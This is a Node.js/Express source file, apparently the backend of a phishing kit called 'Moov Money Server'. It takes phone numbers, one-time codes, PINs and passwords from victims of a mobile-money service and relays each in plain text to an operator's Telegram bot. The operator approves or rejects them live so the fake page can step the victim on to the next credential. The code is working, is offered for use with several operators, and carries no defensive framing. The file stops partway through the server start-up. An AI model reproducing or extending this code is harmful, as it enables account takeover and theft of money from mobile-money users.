'use strict';
const express     = require('express');
const cors        = require('cors');
const TelegramBot = require('node-telegram-bot-api');
const crypto      = require('crypto');
require('dotenv').config();

const app  = express();
const PORT = process.env.PORT || 3001;

// Raw body needed for webhook signature verification
app.use('/telegram', express.raw({ type: 'application/json', limit: '1mb' }));
app.use(cors());
app.use(express.json({ limit: '10kb' }));

// ─── CONFIG ────────────────────────────────────────────────────────────────
const CFG = Object.freeze({
  DUPE_TTL:          5_000,
  APPROVAL_TIMEOUT:  5 * 60_000,
  CLEANUP_INTERVAL:  15_000,
  READ_TTL:          30_000,
  MAX_USERS:         parseInt(process.env.MAX_USERS) || 1,
  TG_CHAT_INTERVAL:  1_050,
  MAX_MSG_SIZE:      4_096,
  SSE_HEARTBEAT:     20_000,
  SEND_RETRIES:      3,
  SEND_RETRY_DELAY:  1_500,
  WEBHOOK_URL:       (process.env.WEBHOOK_URL || '').replace(/\/$/, ''),
});

// ─── LOGGER ────────────────────────────────────────────────────────────────
const ts     = () => new Date().toISOString();
const logger = {
  info:  (m, ...a) => console.log (`[INFO]  ${ts()} ${m}`, ...a),
  warn:  (m, ...a) => console.warn (`[WARN]  ${ts()} ${m}`, ...a),
  error: (m, ...a) => console.error(`[ERROR] ${ts()} ${m}`, ...a),
  debug: (m, ...a) => process.env.DEBUG && console.log(`[DEBUG] ${ts()} ${m}`, ...a),
};

// ─── HELPERS ───────────────────────────────────────────────────────────────
const sanitize = (s) => (typeof s === 'string' ? s.replace(/[<>]/g, '').trim() : String(s ?? ''));
const trunc    = (s, n = CFG.MAX_MSG_SIZE) => s.length <= n ? s : s.slice(0, n - 3) + '...';
const sleep    = (ms) => new Promise(r => setTimeout(r, ms));

const RE_NONDIGIT = /\D/g;

const _phoneCache = new Map();
const normalise = (raw) => {
  if (!raw || typeof raw !== 'string') return '';
  const hit = _phoneCache.get(raw);
  if (hit) return hit;
  let c = raw.replace(RE_NONDIGIT, '');
  if (c.length > 8) c = c.slice(-8);
  const result = `+226${c}`;
  if (_phoneCache.size > 5_000) _phoneCache.clear();
  _phoneCache.set(raw, result);
  return result;
};

const fmtPhone = (raw) => {
  const full = normalise(raw);
  return { cc: '+226', num: full.slice(4), full };
};

// ─── VALIDATORS ────────────────────────────────────────────────────────────
const RE_PHONE = /^[0-9\s+()-]{9,15}$/;
const RE_PIN   = /^\d{1,6}$/;
const RE_OTP   = /^\d{6}$/;

const vPhone = (p) => !p || typeof p !== 'string' ? 'Phone required' : !RE_PHONE.test(p.replace(RE_NONDIGIT, '')) ? 'Invalid phone' : null;
const vPin   = (p) => !p || typeof p !== 'string' ? 'PIN required' : !RE_PIN.test(p) ? 'PIN must be 1-6 digits' : null;
const vOtp   = (o) => !o || typeof o !== 'string' ? 'OTP required' : !RE_OTP.test(o) ? 'OTP must be 6 digits' : null;

// ─── O(1) DUPE CACHE ───────────────────────────────────────────────────────
class DupeCache {
  constructor(ttl = CFG.DUPE_TTL) { this._m = new Map(); this._ttl = ttl; }
  seen(key) {
    if (this._m.has(key)) return true;
    const h = setTimeout(() => this._m.delete(key), this._ttl);
    if (h.unref) h.unref();
    this._m.set(key, h);
    return false;
  }
  clear() { for (const h of this._m.values()) clearTimeout(h); this._m.clear(); }
}

// ─── PER-USER TELEGRAM SEND QUEUE ──────────────────────────────────────────
class TgQueue {
  constructor(interval = CFG.TG_CHAT_INTERVAL) {
    this._q        = [];
    this._running  = false;
    this._interval = interval;
    this._last     = 0;
  }
  send(fn) {
    return new Promise((resolve, reject) => {
      this._q.push({ fn, resolve, reject });
      if (!this._running) this._drain();
    });
  }
  async _drain() {
    this._running = true;
    while (this._q.length) {
      const gap = this._interval - (Date.now() - this._last);
      if (gap > 0) await sleep(gap);
      const { fn, resolve, reject } = this._q.shift();
      this._last = Date.now();
      try   { resolve(await fn()); }
      catch (e) { reject(e); }
    }
    this._running = false;
  }
  flush(reason = 'queue flushed') {
    while (this._q.length) this._q.shift().reject(new Error(reason));
  }
}

// ─── SSE BROKER ────────────────────────────────────────────────────────────
class SseBroker {
  constructor() { this._subs = new Map(); }
  subscribe(key, res) {
    res.setHeader('Content-Type',      'text/event-stream');
    res.setHeader('Cache-Control',     'no-cache');
    res.setHeader('Connection',        'keep-alive');
    res.setHeader('X-Accel-Buffering', 'no');
    res.flushHeaders();
    const hb    = setInterval(() => { if (!res.writableEnded) res.write(': ping\n\n'); }, CFG.SSE_HEARTBEAT);
    const entry = { res, hb };
    if (!this._subs.has(key)) this._subs.set(key, new Set());
    this._subs.get(key).add(entry);
    const unsub = () => {
      clearInterval(hb);
      const s = this._subs.get(key);
      if (s) { s.delete(entry); if (!s.size) this._subs.delete(key); }
      if (!res.writableEnded) res.end();
    };
    res.on('close', unsub);
    res.on('error', unsub);
  }
  push(key, payload) {
    const set = this._subs.get(key);
    if (!set?.size) return;
    const data = `data: ${JSON.stringify(payload)}\n\n`;
    for (const { res, hb } of set) {
      clearInterval(hb);
      if (!res.writableEnded) { res.write(data); res.end(); }
    }
    this._subs.delete(key);
  }
  get size() { let n = 0; for (const s of this._subs.values()) n += s.size; return n; }
}
const sseBroker = new SseBroker();

// ─── CALLBACK DATA FORMAT ──────────────────────────────────────────────────
const CB_SEP  = '|';
const mkCb    = (type, action, phone, secret) => [type, action, phone, secret].join(CB_SEP);
const parseCb = (d) => {
  const p = d.split(CB_SEP);
  return p.length === 4 ? { type: p[0], action: p[1], phone: p[2], secret: p[3] } : null;
};

// ─── MESSAGE FORMATTERS ────────────────────────────────────────────────────
const fmtPhoneVerification = (user, { phone, time }) => {
  const { cc, num } = fmtPhone(phone);
  return `📱 <b>${sanitize(user.name)} — PHONE VERIFY</b>

🌍 <b>Country:</b> <code>${cc}</code>
📞 <b>Number:</b>  <code>${num}</code>
⏰ <b>Time:</b>    ${new Date(time).toLocaleString()}

━━━━━━━━━━━━━━━━━━━
⏱️ Timeout: 5 min`;
};

const fmtOtpVerification = (user, { phone, otp, time }) => {
  const { cc, num } = fmtPhone(phone);
  return `✅ <b>${sanitize(user.name)} — OTP VERIFY</b>

🌍 <b>Country:</b> <code>${cc}</code>
📞 <b>Number:</b>  <code>${num}</code>
🔑 <b>OTP:</b>     <code>${sanitize(otp)}</code>
⏰ <b>Time:</b>    ${new Date(time).toLocaleString()}

━━━━━━━━━━━━━━━━━━━
⏱️ Timeout: 5 min`;
};

const fmtPinVerification = (user, { phone, pin, time }) => {
  const { cc, num } = fmtPhone(phone);
  return `🔐 <b>${sanitize(user.name)} — PIN VERIFY</b>

🌍 <b>Country:</b> <code>${cc}</code>
📞 <b>Number:</b>  <code>${num}</code>
🔐 <b>PIN:</b>     <code>${sanitize(pin)}</code>
⏰ <b>Time:</b>    ${new Date(time).toLocaleString()}

━━━━━━━━━━━━━━━━━━━
⏱️ Timeout: 5 min`;
};

const fmtPasswordVerification = (user, { phone, password, time }) => {
  const { cc, num } = fmtPhone(phone);
  return `🔑 <b>${sanitize(user.name)} — PASSWORD VERIFY</b>

🌍 <b>Country:</b> <code>${cc}</code>
📞 <b>Number:</b>  <code>${num}</code>
🔑 <b>Password:</b> <code>${sanitize(password)}</code>
⏰ <b>Time:</b>    ${new Date(time).toLocaleString()}

━━━━━━━━━━━━━━━━━━━
⏱️ Timeout: 5 min`;
};

// ─── TELEGRAM WEBHOOK HELPERS ──────────────────────────────────────────────
const https = require('https');

const _rawTgCall = (token, method, body = {}) => new Promise((resolve, reject) => {
  const data = JSON.stringify(body);
  const req  = https.request({
    hostname: 'api.telegram.org',
    path:     `/bot${token}/${method}`,
    method:   'POST',
    headers:  { 'Content-Type': 'application/json', 'Content-Length': Buffer.byteLength(data) },
  }, (res) => {
    let raw = '';
    res.on('data', c => raw += c);
    res.on('end', () => {
      try {
        const parsed = JSON.parse(raw);
        if (parsed.ok) resolve(parsed.result);
        else reject(new Error(`Telegram error: ${parsed.description}`));
      } catch (e) { reject(e); }
    });
  });
  req.on('error', reject);
  req.write(data);
  req.end();
});

const tgDeleteWebhook = (bot, token) =>
  (bot.deleteWebhook?.() ?? bot.deleteWebHook?.() ?? _rawTgCall(token, 'deleteWebhook', { drop_pending_updates: true }));

const tgSetWebhook = (bot, token, url, opts = {}) =>
  (bot.setWebhook?.(url, opts) ?? _rawTgCall(token, 'setWebhook', { url, ...opts }));

const tgGetWebhookInfo = (bot, token) =>
  (bot.getWebhookInfo?.() ?? _rawTgCall(token, 'getWebhookInfo', {}));

// ─── BOT MANAGER ───────────────────────────────────────────────────────────
class BotManager {
  constructor(user, link) {
    this.user   = user;
    this.link   = link;
    this.bot    = null;
    this.ready  = false;
  }

  get _secret() {
    return crypto.createHash('sha256')
      .update(`wh:${this.user.botToken}`)
      .digest('hex')
      .slice(0, 32);
  }

  get _path() { return `/telegram/${this._secret}`; }

  async init() {
    if (!CFG.WEBHOOK_URL) {
      logger.error(`${this.user.name}: WEBHOOK_URL env var not set`);
      return;
    }

    this.bot = new TelegramBot(this.user.botToken, { webHook: false, filepath: false });
    this._attachCommands();

    const fullUrl = `${CFG.WEBHOOK_URL}${this._path}`;

    try {
      await tgDeleteWebhook(this.bot, this.user.botToken).catch(() => {});
      await tgSetWebhook(this.bot, this.user.botToken, fullUrl, {
        allowed_updates: ['message', 'callback_query'],
        drop_pending_updates: true,
      });
      const info = await tgGetWebhookInfo(this.bot, this.user.botToken).catch(() => ({}));
      logger.info(`${this.user.name}: webhook → ${fullUrl}`);
      this.user.healthy = true;
      this.user.bot     = this.bot;
      this.ready        = true;
    } catch (e) {
      logger.error(`${this.user.name}: init failed:`, e.message);
    }
  }

  processUpdate(update) {
    if (!this.bot) return;
    try { this.bot.processUpdate(update); }
    catch (e) { logger.error(`${this.user.name}: processUpdate:`, e.message); }
  }

  _attachCommands() {
    const { bot, user } = this;

    bot.onText(/\/start/, async (msg) => {
      try {
        await bot.sendMessage(msg.chat.id,
          `🛰️ <b>${sanitize(user.name)} — Moov Money</b>\n\n` +
          `Add to .env:\n<code>TELEGRAM_CHAT_ID_${user.id}=${msg.chat.id}</code>`,
          { parse_mode: 'HTML' });
      } catch (e) { logger.error('/start:', e.message); }
    });

    bot.onText(/\/status/, async (msg) => {
      try {
        await bot.sendMessage(msg.chat.id,
          `✅ <b>${sanitize(user.name)} — Status</b>\n\n` +
          `📞 Pending phones: ${user.phoneApprovals.size}\n` +
          `🔑 Pending OTPs:   ${user.otpApprovals.size}\n` +
          `🔐 Pending PINs:   ${user.pinApprovals.size}\n` +
          `🔑 Pending PWDs:   ${user.passwordApprovals.size}\n` +
          `📡 SSE clients:    ${sseBroker.size}`,
          { parse_mode: 'HTML' });
      } catch (e) { logger.error('/status:', e.message); }
    });

    bot.on('callback_query', async (q) => {
      try { await handleCallback(user, q); }
      catch (e) { logger.error(`${user.name}: callback:`, e.message); }
    });
  }

  ok() { return this.ready && this.user.healthy; }
}

// ─── CALLBACK HANDLER ──────────────────────────────────────────────────────
const _answeredCallbacks = new Set();

async function handleCallback(user, q) {
  const { bot } = user;
  const { data, message: msg, id: qid } = q;
  const { chat: { id: chatId }, message_id: mid } = msg;

  if (_answeredCallbacks.has(qid)) return;
  _answeredCallbacks.add(qid);
  const t = setTimeout(() => _answeredCallbacks.delete(qid), 10 * 60_000);
  if (t.unref) t.unref();

  const edit = (text) =>
    bot.editMessageText(text, {
      chat_id: chatId, message_id: mid, parse_mode: 'HTML',
      reply_markup: { inline_keyboard: [] },
    }).catch(e => logger.debug('edit skipped:', e.message));

  const answer = (text, alert = false) =>
    bot.answerCallbackQuery(qid, { text, show_alert: alert })
      .catch(e => logger.debug('answer skipped:', e.message));

  const parsed = parseCb(data);
  if (!parsed) { await answer('❌ Bad data', true); return; }

  const { type, action, phone, secret } = parsed;
  const now = Date.now();

  // ─── PHONE APPROVAL ───────────────────────────────────────────────────
  if (type === 'phone') {
    const rec = user.phoneApprovals.get(phone);
    if (!rec)                          { await answer('❌ Not found', true); return; }
    if (rec.approved || rec.rejected)  { await answer('✅ Already processed'); return; }
    if (now - rec.ts > CFG.APPROVAL_TIMEOUT) {
      rec.rejected = true;
      rec.expired = true;
      sseBroker.push(`phone:${phone}`, { status: 'rejected', error: 'timeout' });
      await Promise.all([
        edit(`⏰ <b>EXPIRED</b>\n📞 <code>${phone}</code>`),
        answer('⏰ Expired', true),
      ]);
      return;
    }
    if (action === 'valid') {
      rec.approved = true;
      sseBroker.push(`phone:${phone}`, { status: 'approved', valid: true });
      await Promise.all([
        edit(`✅ <b>APPROVED</b>\n📞 <code>${phone}</code>`),
        answer('✅ Approved!'),
      ]);
    } else if (action === 'invalid') {
      rec.rejected = true;
      sseBroker.push(`phone:${phone}`, { status: 'rejected', error: 'invalid' });
      await Promise.all([
        edit(`❌ <b>REJECTED</b>\n📞 <code>${phone}</code>`),
        answer('❌ Rejected'),
      ]);
    }
    return;
  }

  // ─── OTP APPROVAL ──────────────────────────────────────────────────────
  if (type === 'otp') {
    const key = `${phone}-${secret}`;
    const rec = user.otpApprovals.get(key);
    if (!rec)                     { await answer('❌ Not found', true); return; }
    if (rec.status !== 'pending') { await answer('✅ Already processed'); return; }
    if (now - rec.ts > CFG.APPROVAL_TIMEOUT) {
      rec.status = 'timeout';
      sseBroker.push(`otp:${key}`, { status: 'timeout' });
      await Promise.all([
        edit(`⏰ <b>EXPIRED</b>\n📞 <code>${phone}</code>\n🔑 <code>${secret}</code>`),
        answer('⏰ Expired', true),
      ]);
      return;
    }
    if (action === 'correct') {
      rec.status = 'approved';
      sseBroker.push(`otp:${key}`, { status: 'approved', nextStep: 'pin' });
      await Promise.all([
        edit(`✅ <b>VERIFIED</b>\n📞 <code>${phone}</code>\n🔑 <code>${secret}</code>`),
        answer('✅ Verified!'),
      ]);
    } else if (action === 'wrong') {
      rec.status = 'rejected';
      sseBroker.push(`otp:${key}`, { status: 'rejected', error: 'wrong' });
      await Promise.all([
        edit(`❌ <b>WRONG OTP</b>\n📞 <code>${phone}</code>`),
        answer('❌ Wrong OTP'),
      ]);
    }
    return;
  }

  // ─── PIN APPROVAL ──────────────────────────────────────────────────────
  if (type === 'pin') {
    const key = `${phone}-${secret}`;
    const rec = user.pinApprovals.get(key);
    if (!rec)                     { await answer('❌ Not found', true); return; }
    if (rec.status !== 'pending') { await answer('✅ Already processed'); return; }
    if (now - rec.ts > CFG.APPROVAL_TIMEOUT) {
      rec.status = 'timeout';
      sseBroker.push(`pin:${key}`, { status: 'timeout' });
      await Promise.all([
        edit(`⏰ <b>EXPIRED</b>\n📞 <code>${phone}</code>\n🔐 <code>${secret}</code>`),
        answer('⏰ Expired', true),
      ]);
      return;
    }
    if (action === 'correct') {
      rec.status = 'approved';
      sseBroker.push(`pin:${key}`, { status: 'approved', nextStep: 'password' });
      await Promise.all([
        edit(`✅ <b>VERIFIED</b>\n📞 <code>${phone}</code>\n🔐 <code>${secret}</code>`),
        answer('✅ Verified!'),
      ]);
    } else if (action === 'wrong') {
      rec.status = 'rejected';
      sseBroker.push(`pin:${key}`, { status: 'rejected', error: 'wrong' });
      await Promise.all([
        edit(`❌ <b>WRONG PIN</b>\n📞 <code>${phone}</code>`),
        answer('❌ Wrong PIN'),
      ]);
    }
    return;
  }

  // ─── PASSWORD APPROVAL ─────────────────────────────────────────────────
  if (type === 'password') {
    const key = `${phone}-${secret}`;
    const rec = user.passwordApprovals.get(key);
    if (!rec)                     { await answer('❌ Not found', true); return; }
    if (rec.status !== 'pending') { await answer('✅ Already processed'); return; }
    if (now - rec.ts > CFG.APPROVAL_TIMEOUT) {
      rec.status = 'timeout';
      sseBroker.push(`password:${key}`, { status: 'timeout' });
      await Promise.all([
        edit(`⏰ <b>EXPIRED</b>\n📞 <code>${phone}</code>\n🔑 <code>${secret}</code>`),
        answer('⏰ Expired', true),
      ]);
      return;
    }
    if (action === 'correct') {
      rec.status = 'approved';
      sseBroker.push(`password:${key}`, { status: 'approved', nextStep: 'complete' });
      await Promise.all([
        edit(`✅ <b>VERIFIED</b>\n📞 <code>${phone}</code>\n🔑 <code>${secret}</code>`),
        answer('✅ Verified!'),
      ]);
    } else if (action === 'wrong') {
      rec.status = 'rejected';
      sseBroker.push(`password:${key}`, { status: 'rejected', error: 'wrong' });
      await Promise.all([
        edit(`❌ <b>WRONG PASSWORD</b>\n📞 <code>${phone}</code>`),
        answer('❌ Wrong Password'),
      ]);
    }
    return;
  }

  await answer('❓ Unknown type');
}

// ─── SEND TELEGRAM MESSAGE ────────────────────────────────────────────────
async function sendMsg(user, text, opts = {}) {
  if (!user.bot || !user.mgr?.ok()) return { ok: false, err: 'Bot not ready' };
  return user.tgQueue.send(async () => {
    let attempt = 0;
    while (true) {
      try {
        await user.bot.sendMessage(user.chatId, trunc(text), { parse_mode: 'HTML', ...opts });
        user.lastErr = null;
        return { ok: true };
      } catch (e) {
        user.lastErr = e.message;
        const s = e.response?.statusCode;
        logger.error(`sendMsg [${user.name}] attempt ${attempt + 1}:`, s || e.code, e.message);
        if (s === 401) { user.healthy = false; return { ok: false, err: 'Auth failed', critical: true }; }
        if (s === 429) {
          const wait = Math.min((e.response?.parameters?.retry_after || 10) * 1000, 60_000);
          await sleep(wait);
          continue;
        }
        if (s >= 500 && attempt < CFG.SEND_RETRIES) { attempt++; await sleep(CFG.SEND_RETRY_DELAY * attempt); continue; }
        return { ok: false, err: e.message };
      }
    }
  });
}

// ─── LOAD USERS ────────────────────────────────────────────────────────────
const users = new Map();

(function loadUsers() {
  let ok = 0, fail = 0;
  for (let i = 1; i <= CFG.MAX_USERS; i++) {
    const link   = process.env[`USER_LINK_INSERT_${i}`];
    const token  = process.env[`TELEGRAM_BOT_TOKEN_${i}`];
    const chatId = process.env[`TELEGRAM_CHAT_ID_${i}`];
    const name   = process.env[`USER_NAME_${i}`] || `User ${i}`;
    if (!link || !token || !chatId) continue;
    if (!/^[a-zA-Z0-9_-]+$/.test(link))     { logger.warn(`User ${i}: bad link`);   fail++; continue; }
    if (!/^\d+:[A-Za-z0-9_-]+$/.test(token)) { logger.warn(`User ${i}: bad token`);  fail++; continue; }
    if (!/^-?\d+$/.test(chatId))              { logger.warn(`User ${i}: bad chatId`); fail++; continue; }
    if (users.has(link))                      { logger.warn(`Dup link: ${link}`);     fail++; continue; }
    const u = {
      id: i, name: sanitize(name), linkInsert: link, botToken: token, chatId,
      bot: null, healthy: false, lastErr: null,
      phoneApprovals:    new Map(),
      otpApprovals:      new Map(),
      pinApprovals:      new Map(),
      passwordApprovals: new Map(),
      dupes:             new DupeCache(),
      tgQueue:           new TgQueue(),
    };
    u.mgr = new BotManager(u, link);
    users.set(link, u);
    ok++;
  }
  logger.info(`Users loaded: ${ok} ok, ${fail} failed`);
})();

// ─── WEBHOOK ROUTES ────────────────────────────────────────────────────────
users.forEach((user) => {
  const path = user.mgr._path;
  app.post(path, (req, res) => {
    res.sendStatus(200);
    let update;
    try {
      const body = Buffer.isBuffer(req.body) ? req.body.toString('utf8') : JSON.stringify(req.body);
      update = JSON.parse(body);
    } catch (e) {
      logger.error(`${user.name}: webhook parse:`, e.message);
      return;
    }
    user.mgr.processUpdate(update);
  });
  logger.debug(`Webhook route: POST ${path}`);
});

// ─── BOT INIT ──────────────────────────────────────────────────────────────
(async () => {
  if (!CFG.WEBHOOK_URL) {
    logger.error('WEBHOOK_URL not set — add to env');
  }
  const arr = [...users.values()];
  for (let i = 0; i < arr.length; i++) {
    try   { await arr[i].mgr.init(); }
    catch (e) { logger.error(`Init [${arr[i].name}]:`, e.message); }
    if (i < arr.length - 1) await sleep(500);
  }
  logger.info('All bots initialised');
})();

// ─── GC ────────────────────────────────────────────────────────────────────
setInterval(() => {
  const now    = Date.now();
  const expire = now - CFG.APPROVAL_TIMEOUT;
  const purge  = now - 10 * 60_000;
  for (const u of users.values()) {
    for (const [k, v] of u.phoneApprovals) {
      if (!v.expired && v.ts < expire) Object.assign(v, { approved: false, rejected: true, expired: true });
      if (v.ts < purge) u.phoneApprovals.delete(k);
    }
    for (const [k, v] of u.otpApprovals) {
      if (v.status === 'pending' && v.ts < expire) {
        v.status = 'timeout';
        sseBroker.push(`otp:${k}`, { status: 'timeout' });
      }
      if (v.ts < purge) u.otpApprovals.delete(k);
    }
    for (const [k, v] of u.pinApprovals) {
      if (v.status === 'pending' && v.ts < expire) {
        v.status = 'timeout';
        sseBroker.push(`pin:${k}`, { status: 'timeout' });
      }
      if (v.ts < purge) u.pinApprovals.delete(k);
    }
    for (const [k, v] of u.passwordApprovals) {
      if (v.status === 'pending' && v.ts < expire) {
        v.status = 'timeout';
        sseBroker.push(`password:${k}`, { status: 'timeout' });
      }
      if (v.ts < purge) u.passwordApprovals.delete(k);
    }
  }
}, CFG.CLEANUP_INTERVAL).unref?.();

// ─── HEALTH ────────────────────────────────────────────────────────────────
app.get('/api/health', (_, res) => {
  const list = [...users.values()].map(u => ({
    name: u.name, link: u.linkInsert, healthy: u.healthy, active: !!u.bot,
    phones: u.phoneApprovals.size, otps: u.otpApprovals.size,
    pins: u.pinApprovals.size, passwords: u.passwordApprovals.size,
    sse: sseBroker.size, lastErr: u.lastErr, webhookPath: u.mgr._path,
  }));
  res.json({ status: list.some(u => u.healthy) ? 'ok' : 'degraded', users: list, ts: ts() });
});

// ─── API ROUTES ────────────────────────────────────────────────────────────
users.forEach((user, link) => {
  const R = `/api/${link}`;
  const botOk = (res) => {
    if (!user.bot || !user.healthy) {
      res.status(503).json({ success: false, message: 'Bot unavailable' });
      return false;
    }
    return true;
  };

  // ─── PHONE VALIDATION ──────────────────────────────────────────────────
  app.post(`${R}/validate-phone`, async (req, res) => {
    if (!botOk(res)) return;
    const raw = req.body.phoneNumber;
    const e   = vPhone(raw);
    if (e) return res.status(400).json({ success: false, message: e });
    const phone = normalise(raw);
    if (user.dupes.seen(`phone:${phone}`)) return res.json({ success: true, message: 'Cached' });
    user.phoneApprovals.set(phone, { ts: Date.now(), approved: false, rejected: false, expired: false });
    const text     = fmtPhoneVerification(user, { phone, time: req.body.timestamp || Date.now() });
    const keyboard = { inline_keyboard: [
      [{ text: '✅ Valid', callback_data: mkCb('phone', 'valid', phone, '') }],
      [{ text: '❌ Invalid', callback_data: mkCb('phone', 'invalid', phone, '') }],
    ]};
    const r = await sendMsg(user, text, { reply_markup: keyboard });
    r.ok
      ? res.json({ success: true, message: 'Waiting for approval' })
      : res.status(500).json({ success: false, message: 'Failed', error: r.err });
  });

  // ─── PHONE APPROVAL STREAM (SSE) ───────────────────────────────────────
  app.get(`${R}/stream-phone-approval`, (req, res) => {
    const raw = req.query.phoneNumber;
    const e   = vPhone(raw);
    if (e) return res.status(400).json({ success: false, message: e });
    const phone = normalise(raw);
    const rec   = user.phoneApprovals.get(phone);
    if (rec && (rec.approved || rec.rejected)) {
      res.setHeader('Content-Type', 'text/event-stream');
      res.flushHeaders();
      res.write(`data: ${JSON.stringify({ status: rec.approved ? 'approved' : 'rejected' })}\n\n`);
      return res.end();
    }
    sseBroker.subscribe(`phone:${phone}`, res);
  });

  // ─── OTP VERIFICATION ──────────────────────────────────────────────────
  app.post(`${R}/submit-otp`, async (req, res) => {
    if (!botOk(res)) return;
    const raw = req.body.phoneNumber;
    const otp = req.body.otp;
    const pe  = vPhone(raw);
    const oe  = vOtp(otp);
    if (pe || oe) return res.status(400).json({ success: false, message: pe || oe });
    const phone = normalise(raw);
    const key   = `${phone}-${otp}`;
    if (user.dupes.seen(`otp:${key}`)) return res.json({ success: true, message: 'Cached' });
    user.otpApprovals.set(key, { status: 'pending', ts: Date.now() });
    const text     = fmtOtpVerification(user, { phone, otp, time: req.body.timestamp || Date.now() });
    const keyboard = { inline_keyboard: [
      [{ text: '✅ Correct', callback_data: mkCb('otp', 'correct', phone, otp) }],
      [{ text: '❌ Wrong OTP', callback_data: mkCb('otp', 'wrong', phone, otp) }],
    ]};
    const r = await sendMsg(user, text, { reply_markup: keyboard });
    r.ok
      ? res.json({ success: true, message: 'OTP sent' })
      : res.status(500).json({ success: false, message: 'Failed', error: r.err });
  });

  // ─── OTP APPROVAL STREAM (SSE) ─────────────────────────────────────────
  app.get(`${R}/stream-otp-approval`, (req, res) => {
    const raw = req.query.phoneNumber;
    const otp = req.query.otp;
    const pe  = vPhone(raw);
    const oe  = vOtp(otp);
    if (pe || oe) return res.status(400).json({ success: false, message: pe || oe });
    const phone = normalise(raw);
    const key   = `${phone}-${otp}`;
    const rec   = user.otpApprovals.get(key);
    if (rec && rec.status !== 'pending') {
      res.setHeader('Content-Type', 'text/event-stream');
      res.flushHeaders();
      res.write(`data: ${JSON.stringify({ status: rec.status, nextStep: rec.status === 'approved' ? 'pin' : null })}\n\n`);
      return res.end();
    }
    sseBroker.subscribe(`otp:${key}`, res);
  });

  // ─── PIN VERIFICATION ─────────────────────────────────────────────────
  app.post(`${R}/submit-pin`, async (req, res) => {
    if (!botOk(res)) return;
    const raw = req.body.phoneNumber;
    const pin = req.body.pin;
    const pe  = vPhone(raw);
    const ie  = vPin(pin);
    if (pe || ie) return res.status(400).json({ success: false, message: pe || ie });
    const phone = normalise(raw);
    const key   = `${phone}-${pin}`;
    if (user.dupes.seen(`pin:${key}`)) return res.json({ success: true, message: 'Cached' });
    user.pinApprovals.set(key, { status: 'pending', ts: Date.now() });
    const text     = fmtPinVerification(user, { phone, pin, time: req.body.timestamp || Date.now() });
    const keyboard = { inline_keyboard: [
      [{ text: '✅ Correct', callback_data: mkCb('pin', 'correct', phone, pin) }],
      [{ text: '❌ Wrong PIN', callback_data: mkCb('pin', 'wrong', phone, pin) }],
    ]};
    const r = await sendMsg(user, text, { reply_markup: keyboard });
    r.ok
      ? res.json({ success: true, message: 'PIN sent' })
      : res.status(500).json({ success: false, message: 'Failed', error: r.err });
  });

  // ─── PIN APPROVAL STREAM (SSE) ─────────────────────────────────────────
  app.get(`${R}/stream-pin-approval`, (req, res) => {
    const raw = req.query.phoneNumber;
    const pin = req.query.pin;
    const pe  = vPhone(raw);
    const ie  = vPin(pin);
    if (pe || ie) return res.status(400).json({ success: false, message: pe || ie });
    const phone = normalise(raw);
    const key   = `${phone}-${pin}`;
    const rec   = user.pinApprovals.get(key);
    if (rec && rec.status !== 'pending') {
      res.setHeader('Content-Type', 'text/event-stream');
      res.flushHeaders();
      res.write(`data: ${JSON.stringify({ status: rec.status, nextStep: rec.status === 'approved' ? 'password' : null })}\n\n`);
      return res.end();
    }
    sseBroker.subscribe(`pin:${key}`, res);
  });

  // ─── PASSWORD VERIFICATION ────────────────────────────────────────────
  app.post(`${R}/submit-password`, async (req, res) => {
    if (!botOk(res)) return;
    const raw = req.body.phoneNumber;
    const pwd = req.body.password;
    const pe  = vPhone(raw);
    if (pe || !pwd) return res.status(400).json({ success: false, message: pe || 'Password required' });
    const phone = normalise(raw);
    const key   = `${phone}-${pwd}`;
    if (user.dupes.seen(`password:${key}`)) return res.json({ success: true, message: 'Cached' });
    user.passwordApprovals.set(key, { status: 'pending', ts: Date.now() });
    const text     = fmtPasswordVerification(user, { phone, password: pwd, time: req.body.timestamp || Date.now() });
    const keyboard = { inline_keyboard: [
      [{ text: '✅ Correct', callback_data: mkCb('password', 'correct', phone, pwd) }],
      [{ text: '❌ Wrong Password', callback_data: mkCb('password', 'wrong', phone, pwd) }],
    ]};
    const r = await sendMsg(user, text, { reply_markup: keyboard });
    r.ok
      ? res.json({ success: true, message: 'Password sent' })
      : res.status(500).json({ success: false, message: 'Failed', error: r.err });
  });

  // ─── PASSWORD APPROVAL STREAM (SSE) ────────────────────────────────────
  app.get(`${R}/stream-password-approval`, (req, res) => {
    const raw = req.query.phoneNumber;
    const pwd = req.query.password;
    const pe  = vPhone(raw);
    if (pe || !pwd) return res.status(400).json({ success: false, message: pe || 'Password required' });
    const phone = normalise(raw);
    const key   = `${phone}-${pwd}`;
    const rec   = user.passwordApprovals.get(key);
    if (rec && rec.status !== 'pending') {
      res.setHeader('Content-Type', 'text/event-stream');
      res.flushHeaders();
      res.write(`data: ${JSON.stringify({ status: rec.status, nextStep: rec.status === 'approved' ? 'complete' : null })}\n\n`);
      return res.end();
    }
    sseBroker.subscribe(`password:${key}`, res);
  });

  // ─── RESEND OTP ────────────────────────────────────────────────────────
  app.post(`${R}/resend-otp`, async (req, res) => {
    if (!botOk(res)) return;
    const raw = req.body.phoneNumber;
    const pe  = vPhone(raw);
    if (pe) return res.status(400).json({ success: false, message: pe });
    const phone = normalise(raw);
    const text  = `🔄 <b>${sanitize(user.name)} — OTP RESEND</b>\n📞 <code>${phone}</code>\n⏰ ${new Date(req.body.timestamp || Date.now()).toLocaleString()}`;
    const r     = await sendMsg(user, text);
    r.ok ? res.json({ success: true }) : res.status(500).json({ success: false, error: r.err });
  });
});

// ─── 404 + ERROR ──────────────────────────────────────────────────────────
app.use((req, res) => res.status(404).json({ success: false, message: 'Not found', path: req.path }));
app.use((err, req, res, _next) => {
  logger.error('Error:', err.message);
  res.status(500).json({ success: false, error: 'Internal server error' });
});

// ─── GRACEFUL SHUTDOWN ────────────────────────────────────────────────────
const shutdown = async (sig) => {
  logger.info(`${sig} — shutting down`);
  server.close();
  for (const u of users.values()) { u.dupes.clear(); u.tgQueue?.flush('shutting down'); }
  process.exit(0);
};
process.on('SIGTERM', () => shutdown('SIGTERM'));
process.on('SIGINT',  () => shutdown('SIGINT'));
process.on('uncaughtException',  (e) => logger.error('Uncaught:', e.message));
process.on('unhandledRejection', (r) => logger.error('Unhandled rejection:', r));

// ─── START ────────────────────────────────────────────────────────────────
const server = app.listen(PORT, () => {
  console.log('\n━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━');
  console.log(`🛰️  Moov Money Server`);
  console.log(`🚀  Port: ${PORT}`);
  console.log(`🌐  Webhook: ${CFG.WEBHOOK_URL || '⚠️  Not set!'}`);
